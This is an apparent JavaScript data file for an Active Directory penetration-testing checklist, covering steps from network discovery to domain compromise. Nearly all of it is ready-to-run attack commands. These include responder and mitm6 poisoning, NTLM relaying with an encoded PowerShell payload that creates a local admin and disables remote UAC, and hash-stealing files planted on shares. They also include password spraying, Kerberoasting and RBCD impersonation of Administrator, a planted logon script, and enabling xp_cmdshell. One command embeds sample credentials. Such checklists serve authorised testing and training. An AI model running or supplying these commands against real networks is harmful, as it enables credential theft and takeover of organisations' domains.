checklist["windows_ad"] = [
    {
        chapter: "1. Preparation",
        checks: [
            {
                title: "Detect & add networks (responder, ip route, nmap)",
                description: "Find reachable subnets and hosts, add routes and sweep them.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "Passive discovery (responder analyze mode)",
                        "command": `# 1. Listen passively with responder in analyze mode (no poisoning)
# Note: shows hostnames, subnets, Windows versions and LLMNR/NBT-NS usage
responder -I {{NIC}} -A`
                    },
                    {
                        "description": "Interfaces, routes & neighbours of the current host",
                        "command": `# 1. Routes, interfaces and neighbours of the current host
# Note: look for extra interfaces or subnets you can reach or pivot to
ip route
ip addr
ip neigh
arp -a`
                    },
                    {
                        "description": "Add or remove routes",
                        "command": `# 1. Add a route to a single subnet (adjust the subnet, gateway and interface)
ip route add 10.1.0.0/23 via 10.1.3.254 dev {{NIC}}

# 1a. Add/remove routes for 10.10.1-255.0/24 in one go
for i in {1..255}; do ip route add 10.10.$i.0/24 via 10.10.19.1 dev eth0 ;done

# 2. Delete the routes from 1a again when you no longer need them
for i in {1..255}; do ip route del 10.10.$i.0/24 via 10.10.19.1 dev eth0 ;done`
                    },
                    {
                        "description": "Sweep subnets one by one (nmap)",
                        "command": `# 1. SYN-scan 10.10.1.0/24 - 10.10.255.0/24 with one output file per subnet
# Note: output files without live hosts are deleted
for i in {1..255}; do
    out="nmap_10.10.$i.0_out.txt"
    nmap -sS "10.10.$i.0/24" -oN "$out" -vvv
    if ! grep -q "Host is up" "$out"; then
        rm -f "$out"
    fi
done`
                    },
                ]
            },
            {
                title: "Hosts file, krb5.conf & relay list (nxc)",
                description: "Generate /etc/hosts, krb5.conf and a relay target list with nxc.",
                code: `# 1. Append the hostname/FQDN of the target (DC) to /etc/hosts
nxc smb {{RHOST}} --generate-hosts-file /etc/hosts

# 2. Generate krb5.conf (needed for Kerberos / -k)
nxc smb {{RHOST}} --generate-krb5-file /etc/krb5.conf

# 3. Hosts without SMB signing -> relay_list.txt (relay targets)
# Note: pass a subnet instead of a single IP to check a whole range
nxc smb {{RHOST}} --gen-relay-list relay_list.txt
`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "2. AD status: no usernames, no passwords",
        checks: [
            {
                title: "IPv6 DNS takeover (mitm6, ntlmrelayx.py)",
                description: "Become the clients' IPv6 DNS server (mitm6) and relay to LDAPS.",
                code_language: synt_bash,
                code: `# Requirements:
# - Your machine is on the internal AD network
# - IPv6 enabled on clients (default) and rogue DHCPv6 not blocked
# - Warning: max. 5 minutes per run - it can disrupt client connectivity

# Reference: https://github.com/dirkjanm/mitm6

# 1. Terminal 1: relay to LDAPS on the DC + fake WPAD (dump in ./loot)
ntlmrelayx.py -6 -t ldaps://{{RHOST}} -wh 'testfakepad'.'{{DOMAIN}}'.'{{ROOTDNS}}' -l loot

# 1a. Or relay to plain LDAP when LDAPS is not available
ntlmrelayx.py -6 -t ldap://{{RHOST}} -wh 'testfakepad'.'{{DOMAIN}}'.'{{ROOTDNS}}' -l loot

# 2. Terminal 2: mitm6 becomes the clients' DNS server
mitm6 -d '{{DOMAIN}}'.'{{ROOTDNS}}'

# 3. Wait for a client to renew (e.g. reboot), then check ./loot
<...>`
            },
            {
                title: "LLMNR poisoning (responder)",
                description: "Poison LLMNR/NBT-NS and capture NTLMv2 hashes.",
                code_language: synt_bash,
                code: `# Requirements:
# - this can be ran if your machine is part of the internal AD network
# - it won't work if LLMNR and NBT-NS is disabled in the network

# Reference: https://tcm-sec.com/llmnr-poisoning-and-how-to-prevent-it/

# 1. Start responder to poison LLMNR/NBT-NS requests and capture the hashes
# Note: SMB and HTTP must be On in Responder.conf (Off only when relaying)
responder -I {{NIC}} -Pv

# 2. Wait, or browse to a non-existent share from a workstation
# Note: crack the captured NTLMv2 hashes offline with hashcat mode 5600
...
`
            },
            {
                title: "relay attacks (ntlmrelayx.py, nxc)",
                description: "Relay captured authentications",
                code_language: synt_bash,
                code: ``,
                command_list: [
                    {
                        "description": "SMB relay (SMB signing not enforced)",
                        "command": `# Requirements:
# Your machine is on the internal AD network
# Targets with SMB signing disabled (or enabled but not required)
# Responder's SMB/HTTP servers Off (ntlmrelayx needs those ports)

# Reference: https://tcm-sec.com/smb-relay-attacks-and-how-to-prevent-them/

# 1. Check SMB signing (not required = relayable)
nxc smb {{RHOST}}

# 2. Put all relayable hosts in targets.txt, one IP address per line
# Note: nxc --gen-relay-list (Preparation) does this for a subnet
...

# 3. Start responder (SMB and HTTP Off in Responder.conf)
responder -I {{NIC}} -Pv

# 4. Start ntlmrelayx: relays to targets.txt
# Note: dumps SAM where the relayed user is local admin
sudo ntlmrelayx.py -tf targets.txt -smb2support --no-http-server # this will dump the SAM hashes

# 4a. Or run a command: adds local admin tempUserG:DiffPword951
# and disables remote UAC (LocalAccountTokenFilterPolicy=1)
sudo ntlmrelayx.py -tf targets.txt -smb2support --no-http-server -c "powershell -enc bgBlAHQAIAB1AHMAZQByACAAIgB0AGUAbQBwAFUAcwBlAHIARwAiACAAIgBEAGkAZgBmAFAAdwBvAHIAZAA5ADUAMQAiACAALwBhAGQAZAAgADsAIABuAGUAdAAgAGwAbwBjAGEAbABnAHIAbwB1AHAAIABBAGQAbQBpAG4AaQBzAHQAcgBhAHQAbwByAHMAIAAiAHQAZQBtAHAAVQBzAGUAcgBHACIAIAAvAGEAZABkACAAOwAgAHIAZQBnACAAYQBkAGQAIAAiAEgASwBMAE0AXABTAE8ARgBUAFcAQQBSAEUAXABNAGkAYwByAG8AcwBvAGYAdABcAFcAaQBuAGQAbwB3AHMAXABDAHUAcgByAGUAbgB0AFYAZQByAHMAaQBvAG4AXABQAG8AbABpAGMAaQBlAHMAXABTAHkAcwB0AGUAbQAiACAALwB2ACAATABvAGMAYQBsAEEAYwBjAG8AdQBuAHQAVABvAGsAZQBuAEYAaQBsAHQAZQByAFAAbwBsAGkAYwB5ACAALwB0ACAAUgBFAEcAXwBEAFcATwBSAEQAIAAvAGQAIAAxACAALwBmAA=="`
                    },
                    {
                        "description": "SMB relay (SMB signing enforced - SEPT 2026)",
                        "command": `# 1. Requires two accounts (https://github.com/aas-n/reauthx)
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M reauth_swap -o PROBE_USER=user2 PROBE_PASS=Password2
python3 patchcheck.py '{{DOMAIN}}.{{ROOTDNS}}/{{USERNAME}}:{{PASSWORD}}@{{RHOST}}' --probe 'user2:Passw0rd2'

# 2. Create the variable on the same host you're coercing from
NAME="$(python3 coerce_name.py {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} --mode unicode --raw)"

# 3. Add the DNS record to the DC
bloodyAD -u '{{USERNAME}}' -p '{{PASSWORD}}' -d '{{DOMAIN}}.{{ROOTDNS}}' --host '{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' add dnsRecord "$NAME" {{LHOST}}

# 4. Setup the relay to the target
python3 krbrelayx.py -t smb://{{RHOST}} --reauth-bypass '{{DOMAIN}}.{{ROOTDNS}}/{{USERNAME}}:{{PASSWORD}}'

# 5. Coerce the target (forcefully authenticate)
nxc smb {{RHOST}} -u '{{USERNAME}}' -p {{PASSWORD}} -M coerce_plus -o LISTENER="$NAME" M=Petitpotam

# option 2 for relaying
ntlmrelayx.py -t ldap://172.16.5.5 --reauth-bypass 'inlanefreight/adunn:SyncMaster757' -smb2support --shadow-credentials
ntlmrelayx.py -t smb://172.16.5.5 --reauth-bypass 'inlanefreight/adunn:SyncMaster757' -smb2support `
                    },
                    {
                        "description": "LDAP(s) coercion relay",
                        "command": `# 1. Check if the target DC has signing/ channel bind disabled
nxc ldap {{RHOST}}

# 2. Check if the computer account you want to authenticate as, can be coerced
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M coerce_plus

# 3. If the account can be coerced, setup ntlmrelayx.py to ldap(s)
ntlmrelayx.py -debug -t ldap://{{RHOST}} -smb2support --remove-sign-seal --shadow-credentials 

# OPTIONAL:
# --dump-gmsa 
# --dump-laps 

# 4. Start the coercion attack
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M coerce_plus -o L={{LHOST}}`
                    },
                    {
                        "description": "http(s) coercion to ldap(s)",
                        "command": `# 1. Check if the target DC has signing/ channel bind disabled
nxc ldap {{RHOST}}

# 2. Check if the computer account you want to authenticate as, can be coerced
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M webdav

# 3. If the account can be coerced, setup ntlmrelayx.py to ldap(s)
ntlmrelayx.py -debug -t ldap://{{RHOST}} -smb2support --remove-sign-seal --shadow-credentials 

# OPTIONAL:
# --dump-gmsa
# --dump-laps

# 4. Start the coercion attack
coercer coerce -u '{{USERNAME}}' -p '{{PASSWORD}}' -d '{{DOMAIN}}'.'{{ROOTDNS}}' --auth-type http -t {{RHOST}} -l {{LHOST}}`
                    }
                ]
            },

            {
                title: "NTLMv2 hash theft via writable share (ntlm_theft, responder)",
                description: "Drop hash-stealing files on a writable share and capture NTLMv2 hashes.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "ntlm_theft + smbclient (null/guest write access)",
                        "command": `# 1. Generate all payload types (.lnk, .scf, .url, ...)
python3 ntlm_theft.py -g all -s {{LHOST}} -f malicious

# 2. Connect to the writable share
smbclient //{{RHOST}}/DocumentsShare
smbclient //{{RHOST}}/DocumentsShare -U guest% -N
smbclient //{{RHOST}}/DocumentsShare -U guest%''

# 3. In smbclient (from the payload folder): upload all
smb: \\> prompt off;
smb: \\> mput *

# 4. Capture the NTLMv2 hashes with responder when a user browses the share
responder -I {{NIC}} -Pv

# 4a. Or analyze mode (the payloads connect to you directly)
responder -I {{NIC}} -A -v
`
                    },
                    {
                        "description": "nxc drop-library-ms module (valid credentials)",
                        "command": `# 1. Create a .library-ms file pointing to your machine on the writable shares
# Note: capture the hashes with responder (see the previous entry)
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M drop-library-ms -o NAME=FILE_TEST SERVER={{LHOST}}

# 2. Remove the file again when you are done
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M drop-library-ms -o NAME=FILE_TEST SERVER={{LHOST}} CLEANUP=True`
                    },
                ]
            },
            {
                title: "Anonymous SMB enumeration (nxc)",
                description: "Can a null session or guest list and read shares?",
                code: `# 1. List the shares with a null session (empty username and password)
nxc smb {{RHOST}} -u '' -p '' --shares

# 2. List the shares with the guest account and an empty password
# Note: READ -> browse it; WRITE -> try NTLMv2 hash theft
nxc smb {{RHOST}} -u 'guest' -p '' --shares
`,
                code_language: synt_bash,
            },
            {
                title: "RID bruteforce (ridenum.py, nxc)",
                description: "Build a user list by brute-forcing RIDs (null or guest session).",
                code: `# 1. Brute-force RIDs 500 - 50000 with a null session (ridenum.py)
ridenum.py {{RHOST}} 500 50000

# 1a. Or use the guest account with an empty password (RIDs 500 - 5000)
ridenum.py {{RHOST}} 500 5000 Guest ''

# 2. Alternative with nxc: null session first, then the guest account
# Note: save the SidTypeUser names to users.txt
nxc smb {{RHOST}} -u '' -p '' --rid-brute
nxc smb {{RHOST}} -u 'Guest' -p '' --rid-brute`,
                code_language: synt_bash,
            },
            {
                title: "Anonymous RPC enumeration (rpcclient)",
                description: "Connect to RPC with a null or guest session to enumerate domain users, groups and user details.",
                code: `# 1. Connect with a null session (empty username, no password)
rpcclient -U '' -N {{RHOST}}

# 1a. Or connect with the guest account and no password
rpcclient -U 'guest' -N {{RHOST}}

# 2. Useful commands inside the rpcclient session:
# enumdomusers - list all domain users with their RID
# enumdomgroups - list all domain groups
# querydominfo - show domain information (e.g. number of users)

rpcclient $> enumdomusers
        user:[Administrator] rid:[0x1f4]
        user:[Guest] rid:[0x1f5]
        ....
        user:[G.Goldberg] rid:[0x458]

# 3. Details of one user by RID (check the description)
rpcclient $> queryuser 0x458
        User Name   :   G.Goldberg
        Full Name   :
        Home Drive  :
        ....`,
                code_language: synt_bash,
            },
            {
                title: "Anonymous LDAP enumeration (ldapsearch)",
                description: "Anonymous LDAP bind allowed? Dump the directory (users, passwords in attributes).",
                code: `# 1. Get the base DN (anonymous)
ldapsearch -H ldap://{{RHOST}} -x -s base namingContexts

# 2. Dump all objects under the base DN anonymously
ldapsearch -H ldap://{{RHOST}} -x -b "DC={{DOMAIN}},DC={{ROOTDNS}}"

# 3. Got objects? Search the output for:
- description
- info
- pwd
- the domain name itself
- default
- legacy
- vault
- password
`,
                code_language: synt_bash,
            },
            {
                title: "Kerberos username enumeration (kerbrute)",
                description: "Find valid usernames via Kerberos pre-auth (no lockouts).",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "Generic username wordlists",
                        "command": `# 1. Brute-force valid usernames with a large username wordlist
# Note: valid accounts are printed as VALID USERNAME; save them to users.txt
kerbrute userenum --domain '{{DOMAIN}}'.'{{ROOTDNS}}' --dc {{RHOST}} /usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt

# 1a. Or use a wordlist of first names
kerbrute userenum --domain '{{DOMAIN}}'.'{{ROOTDNS}}' --dc {{RHOST}} /usr/share/wordlists/seclists/Usernames/Names/names.txt`
                    },
                    {
                        "description": "Usernames from the target website (cewl)",
                        "command": `# 1. Wordlist from the target website (if there is one)
cewl --output cewl-usernames.txt --depth 5 --min-word-length 2 http://{{RHOST}}

# 2. Validate the generated words as usernames with kerbrute
kerbrute userenum --domain '{{DOMAIN}}'.'{{ROOTDNS}}' --dc {{RHOST}} cewl-usernames.txt`
                    },
                    {
                        "description": "Usernames from first & last names (ADUserGen)",
                        "command": `# Use this when you found real names (website, documents)
# Reference: https://github.com/0xKirito/ADUserGen

# 1. Clone ADUserGen
git clone https://github.com/0xKirito/ADUserGen

# 2. Create users.txt with one "first_name last_name" per line, for example:
# first_name last_name
# first_name_2 last_name_2

# 3. Generate username formats (e.g. first.last, flast) into possible_users.txt
# Note: validate possible_users.txt with kerbrute userenum afterwards
python3 ADUserGen/AD_usernames_generator.py -u users.txt -o possible_users.txt
`
                    },
                ]
            },
        ]
    },
    {
        chapter: "3. AD status: valid usernames, no passwords",
        checks: [
            {
                title: "AS-REP roasting (DONT_REQ_PREAUTH, impacket, nxc, kerbrute)",
                description: "Roast users without Kerberos pre-auth and crack offline.",
                code: `# 1. AS-REP roast users.txt (no password needed)
GetNPUsers.py '{{DOMAIN}}'.'{{ROOTDNS}}'/ -usersfile users.txt -format hashcat -outputfile asreproast.txt

# 1a. Using nxc
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --asreproast asreproast.txt
nxc ldap {{RHOST}} -u users.txt -p '' --asreproast asreproast.txt

# 1b. kerbrute: enumerate users and save AS-REP hashes
# Note: crack the hashes with hashcat mode 18200
kerbrute userenum --domain '{{DOMAIN}}'.'{{ROOTDNS}}' --dc {{RHOST}} users.txt --hash-file asreproast.txt`,
                code_language: synt_bash,
            },
            {
                title: "Password spraying (nxc)",
                description: "Spray common passwords and username-based passwords against your user list over SMB with nxc.",
                code: `# Warning: check the lockout policy first and stay below it

# 1. Spray a list of common passwords against all users
nxc smb {{RHOST}} -u users.txt -p common-passwords.txt

# 2. Try each username as its own password (user1:user1, user2:user2, ...)
nxc smb {{RHOST}} -u users.txt -p users.txt --no-bruteforce --continue-on-success

# 3. Create lowercase and uppercase versions of the usernames
cat users.txt | awk '{print tolower($0)}' > users-lowercase.txt
cat users.txt | awk '{print toupper($0)}' > users-uppercase.txt

# 4. Spray the lowercase and uppercase usernames as passwords against all users
nxc smb {{RHOST}} -u users.txt -p users-lowercase.txt
nxc smb {{RHOST}} -u users.txt -p users-uppercase.txt
`,
                code_language: synt_bash,
            },
            {
                title: "Password spraying (cewl, keywords & seasons)",
                description: "Spray passwords from the website or season/year combinations.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "Website wordlist (cewler, munge.py)",
                        "command": `# Warning: check the lockout policy first and stay below the threshold

# 1. Wordlists from the website (lowercase + original case)
cewler --output cewler-lowercase.txt --depth 5 --lowercase --min-word-length 2 http://{{RHOST}}
cewler --output cewler.txt --depth 5 --min-word-length 2 http://{{RHOST}}

# 2. Optional: add variations (leetspeak, appended numbers, ...) with munge.py
python3 munge.py -l 7 -i cewler.txt -o cewler-munged.txt

# 3. Spray each generated list against all users
nxc smb {{RHOST}} -u users.txt -p cewler-lowercase.txt
nxc smb {{RHOST}} -u users.txt -p cewler.txt
nxc smb {{RHOST}} -u users.txt -p cewler-munged.txt`
                    },
                    {
                        "description": "Keywords & seasons (Python generator)",
                        "command": `# Warning: check the lockout policy first and stay below the threshold

# 1. Save the code below as kw_seasons.py, adjust years/keywords,
# run: python3 kw_seasons.py > kw_seasons.txt (e.g. Summer2023)
"""
years = [str(y) for y in range(2023, 2024)] # < adjust the years if needed
keywords = ["winter", "Winter", "spring", "Spring", "summer", "Summer", "fall", "Fall", "autumn", "Autumn"] # < more keywords here
seps = ["", "-", "_"]
out = []
for y in years:
  for k in keywords:
    for sp in seps:
      out.append(f"{y}{sp}{k}")
      out.append(f"{k}{sp}{y}")
for w in sorted(set(out)):
  print(w)
"""

# 2. Spray the generated list against all users
nxc smb {{RHOST}} -u users.txt -p kw_seasons.txt`
                    },
                ]
            },
        ]
    },
    {
        chapter: "4. AD status: valid credentials (low-privileged user)",
        checks: [
            {
                title: "Initial enumeration checks (nxc)",
                description: "Export all users, the password policy and the domain SID.",
                code: `# 1. Gather domain functional level
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --query "(objectClass=domainDNS)" "msDS-Behavior-Version"

# 2. Gather users, pass-pol and domain SID
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --users-export users.txt --pass-pol --get-sid --find-delegation 

# 3. Users with badPwdCount and description (check before spraying)
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --users

# 4. Find users with constrained/ unconstrained delegation rights
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --find-delegation
`,
                code_language: synt_bash,
            },
            {
                title: "ADWS/ LDAP - Domain dump (adwsdomaindump, ldapdomaindump)",
                description: "Dump users, groups, computers and policies to readable files.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "ADWSDomaindump over ADWS, port 9389 (stealthier)",
                        "command": `# 1. Make the DC's FQDN resolve (/etc/hosts)
sudo vim /etc/hosts

# 2. Dump via AD Web Services (TCP 9389) instead of LDAP
adwsdomaindump -u '{{DOMAIN}}.{{ROOTDNS}}\\{{USERNAME}}' -p '{{PASSWORD}}' -n '{{RHOST}}' '{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}'

# 3. Dump everything and also write BloodHound-compatible output to ./out
adwsdomaindump -u '{{DOMAIN}}.{{ROOTDNS}}\\{{USERNAME}}' -p '{{PASSWORD}}' -n '{{RHOST}}' '{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}' --all --bloodhound -o ./out`
                    },
                    {
                        "description": "LDAPDomaindump over LDAP/LDAPS",
                        "command": `# 1. Make the DC's FQDN resolve (/etc/hosts)
sudo vim /etc/hosts

# 2. Dump the domain over LDAP to HTML/JSON/grep files
# 2a. Use the ldaps:// variant when plain LDAP is refused
ldapdomaindump -u '{{DOMAIN}}'.'{{ROOTDNS}}'\\\\'{{USERNAME}}' -p '{{PASSWORD}}' ldap://{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}
ldapdomaindump -u '{{DOMAIN}}'.'{{ROOTDNS}}'\\\\'{{USERNAME}}' -p '{{PASSWORD}}' ldaps://{{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}}

# 3. Search domain_users.json for:
- description
- info
- pwd
- the domain name itself
- default
- legacy
- vault
- password`
                    },
                ]
            },
            {
                title: "BloodHound collection (bloodhound-python, nxc, rusthound-ce)",
                description: "Collect BloodHound data and find attack paths from your users.",
                code: `# 1. Collect all data with bloodhound-python (BloodHound CE format)
bloodhound-python -v -u '{{USERNAME}}' -p '{{PASSWORD}}' -d '{{DOMAIN}}'.'{{ROOTDNS}}' -dc '{{HOSTNAME}}'.'{{DOMAIN}}'.'{{ROOTDNS}}' -ns {{NAMESERVER}} -c All

# 1a. Or collect with nxc (BloodHound CE format)
nxc ldap '{{HOSTNAME}}'.'{{DOMAIN}}'.'{{ROOTDNS}}' -u '{{USERNAME}}' -p '{{PASSWORD}}' --bloodhound --collection All --dns-server {{NAMESERVER}}

# 1b. Or collect with rusthound-ce (-z zips the output)
# Note: import in BloodHound CE, mark owned users, check their paths
rusthound-ce --domain '{{DOMAIN}}'.'{{ROOTDNS}}' -u '{{USERNAME}}' -p '{{PASSWORD}}' -z`,
                code_language: synt_bash,
            },
            {
                title: "Quick-win vulnerabilities (nxc)",
                description: "Check for known vulnerabilities with nxc modules (detection only).",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "CVE enum, GPP, tombstone objects",
                        "command": `# 1. SMB: known CVEs, noPac, PrintNightmare, coercion, AD CS
# Note: use the latest nxc version, module names change between releases
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M enum_cve -M nopac -M printnightmare -M remove-mic -M coerce_plus -M enum_ca

# 2. GPP passwords and autologon credentials in SYSVOL
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M gpp_autologin -M gpp_password

# 3. Check if you have tombstone permissions (restore deleted AD object)
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M tombstone -o ACTION=query`
                    },
                    {
                        "description": "BadSuccessor",
                        "command": `# 1. LDAP: BadSuccessor (needs a 2025 DC) and pre-2000 computer accounts
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M badsuccessor -M pre2k

# 1a. BadSuccessor exploit: create a dMSA in an OU you control
# that inherits the rights of the target account (svc_deploy)
bloodyAD -k ccache=./ryan.ccache -u ryan.brooks --dc-ip {{RHOST}} --host {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} -d {{DOMAIN}}.{{ROOTDNS}} add badsuccessor -t "CN=svc_deploy,OU=ServiceAccounts,DC={{DOMAIN}},DC={{ROOTDNS}}" --ou "OU=DMSAHolder,DC={{DOMAIN}},DC={{ROOTDNS}}" pentest_dmsa`
                    },

                ]
            },
            {
                title: "Kerberoasting (GetUserSPNs.py, nxc)",
                description: "Request tickets for accounts with an SPN and crack them offline.",
                code: `# 1. Request TGS tickets for all kerberoastable accounts (impacket)
GetUserSPNs.py '{{DOMAIN}}'.'{{ROOTDNS}}'/'{{USERNAME}}':'{{PASSWORD}}' -dc-ip {{RHOST}} -request -outputfile hashes.kerberoast

# 1a. Alternative with nxc
# Note: crack the hashes with hashcat mode 13100 (RC4) or 19700 (AES256)
nxc ldap {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --kerberoast kerberoast.txt`,
                code_language: synt_bash,
            },
            {
                title: "ESC vulnerabilities (certipy)",
                description: "Find vulnerable certificate templates and CAs (ESC1, ESC8, ...).",
                code: `# 1. Vulnerable templates and CAs (saved to text/JSON)
# Note: the ESC number in the output tells you which AD CS attack to use
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled

# 1a. On SSL errors: plain LDAP (389), simple bind
certipy find -u '{{USERNAME}}@{{DOMAIN}}.{{ROOTDNS}}' -p '{{PASSWORD}}' -dc-ip {{RHOST}} -vulnerable -enabled -ldap-scheme ldap -ldap-port 389 -no-ldap-signing -no-ldap-channel-binding -ldap-simple-auth`,
                code_language: synt_bash,
            },
            {
                title: "Authenticated share enumeration (nxc, smbcacls, smbclient)",
                description: "List, spider and download your accessible shares; check permissions.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "nxc - list shares & spider their contents",
                        "command": `# 1. List the shares and your access (READ/WRITE) on each of them
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --shares

# 2. List all files on readable shares (spider_plus, JSON output)
nxc smb {{RHOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' --shares -M 'spider_plus' -o OUTPUT_FOLDER=./`
                    },
                    {
                        "description": "smbcacls - permissions on the SYSVOL scripts folder",
                        "command": `# 1. Show the ACL of the scripts folder in SYSVOL
# Note: write access? Plant a logon script (bloodyAD scriptPath)
smbcacls //{{RHOST}}/SYSVOL '{{DOMAIN}}.{{ROOTDNS}}\\scripts' -U '{{USERNAME}}%{{PASSWORD}}'`
                    },
                    {
                        "description": "smbclient - browse, download & upload",
                        "command": `# 1. Connect to a share
smbclient //{{RHOST}}/{{SHARE}} -U '{{USERNAME}}'%'{{PASSWORD}}'

# 2. Optional: download the share recursively
recurse ON;
prompt OFF;
mget *;

# 3. Optional: download a single file (inside the smbclient session)
get <file.txt>

# 4. Optional: upload a single file to the share (inside the smbclient session)
put <file.txt>
`
                    },
                ]
            },
            {
                title: "SMB relay to LDAPS with coercion (coerce_plus, ntlmrelayx.py, RBCD)",
                description: "Coerce + relay to LDAPS to set RBCD, then impersonate Administrator.",
                code_language: synt_bash,
                code: `# Summary: ntlmrelayx creates a computer account with RBCD on the coerced host,
# so the new account can impersonate any user on that machine via S4U2Proxy

# Requirements:
# - LDAP signing and channel binding must be disabled/not enforced on the DC
# - Machine Account Quota > 0 (default 10)
# - LDAPS on the DC (needed to create computer accounts)
# - RBCD is set on the relayed machine only
# - Impersonated user not in Protected Users / not 'sensitive'

# Reference: https://labs.jumpsec.com/ntlm-relaying-making-the-old-new-again/ - # LDAP Signing - RBCD

# 1. Check the Machine Account Quota of the domain (must be > 0)
nxc ldap {{DOMAIN}}.{{ROOTDNS}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -M maq

# 2. Terminal 1: relay to LDAPS (--delegate-access = account + RBCD)
impacket-ntlmrelayx -t ldaps://{{DOMAIN}}.{{ROOTDNS}} --delegate-access --remove-mic -smb2support

# 3. Terminal 2: coerce the target machine to authenticate to your listener
nxc smb {{TARGET_HOST}} -u '{{USERNAME}}' -p '{{PASSWORD}}' -d '{{DOMAIN}}'.'{{ROOTDNS}}' -M coerce_plus -o LISTENER={{LHOST}}

# Expected output from ntlmrelayx:
# [*] (SMB): Authenticating against ldaps://{{DOMAIN}}.{{ROOTDNS}} SUCCEED
# [*] Adding new computer with username: XXXXXXXX$ and password: YYYYYYYY result: OK
# [*] Delegation rights modified succesfully!
# [*] XXXXXXXX$ can now impersonate users on {{TARGET_HOST}}$ via S4U2Proxy

# 4. CIFS ticket as Administrator, with the new computer account
impacket-getST -spn 'cifs/{{TARGET_HOST}}.{{DOMAIN}}.{{ROOTDNS}}' -impersonate "Administrator" '{{DOMAIN}}'/'{{NEW_COMPUTER}}$':'{{NEW_PASSWORD}}' -dc-ip {{RHOST}}

# 5. Use the ticket (e.g. nxc or psexec.py)
export KRB5CCNAME=Administrator@{{TARGET_HOST}}.{{DOMAIN}}.{{ROOTDNS}}@{{DOMAIN}}.{{ROOTDNS}}.ccache
nxc smb {{TARGET_HOST}} --use-kcache
psexec.py -k {{TARGET_HOST}}.{{DOMAIN}}.{{ROOTDNS}}`
            },
            {
                title: "Dump AD DNS records (adidnsdump)",
                description: "Dump all AD DNS records - find hidden hosts.",
                code: `# 1. All DNS records to CSV (-r resolves hidden records)
adidnsdump {{RHOST}} -u '{{DOMAIN}}\\{{USERNAME}}' -p '{{PASSWORD}}' --outfile dns_records.csv -r`,
                code_language: synt_bash,
            },
            {
                title: "Writable objects & attributes (bloodyAD)",
                description: "Find writable AD objects/attributes and abuse them (e.g. logon script).",
                code: `# 1. List all objects and attributes your user has write access to
bloodyAD -u {{USERNAME}} -p '{{PASSWORD}}' -d {{DOMAIN}}.{{ROOTDNS}} --host {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} get writable --detail

# 2. Set a user's logon script (runs at its next logon)
# Note: pwn.bat must exist in NETLOGON (= SYSVOL/scripts)
bloodyAD -u {{USERNAME}} -p '{{PASSWORD}}' -d {{DOMAIN}}.{{ROOTDNS}} --host {{HOSTNAME}}.{{DOMAIN}}.{{ROOTDNS}} set object {{SAM.USERNAME}} scriptPath -v 'pwn.bat'`,
                code_language: synt_bash,
            },
            {
                title: "Enumeration & exploitation (mssqlclient.py)",
                description: "MSSQL: capture the service hash, impersonate, run commands, linked servers.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "Connect, capture a hash & impersonate logins",
                        "command": `# 1. Connect with Windows (domain) authentication
mssqlclient.py -windows-auth '{{DOMAIN}}'/'{{USERNAME}}':'{{PASSWORD}}'@{{RHOST}}

# 2. Inside the session: list a directory on the SQL server
xp_dirtree 'C:\\'
xp_dirtree c:\\

# 3. Coerce the SQL service account to you (responder/ntlmrelayx)
xp_dirtree //{{LHOST}}/randomShare

# 4. Check which logins you can impersonate (repeat this for every user you own)
SELECT distinct b.name FROM sys.server_permissions a INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id WHERE a.permission_name = 'IMPERSONATE';

# 5. Impersonate one of the logins found in step 4
EXECUTE AS LOGIN = '<TARGET-USERNAME>';`
                    },
                    {
                        "description": "Command execution (xp_cmdshell)",
                        "command": `# In mssqlclient.py; needs sysadmin (or impersonate one)

# 1. Execute an OS command
xp_cmdshell 'whoami'

# 2. If xp_cmdshell is disabled, enable it and repeat step 1
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;

# 3. Disable xp_cmdshell again when you are done (cleanup)
EXEC sp_configure 'xp_cmdshell', 0;
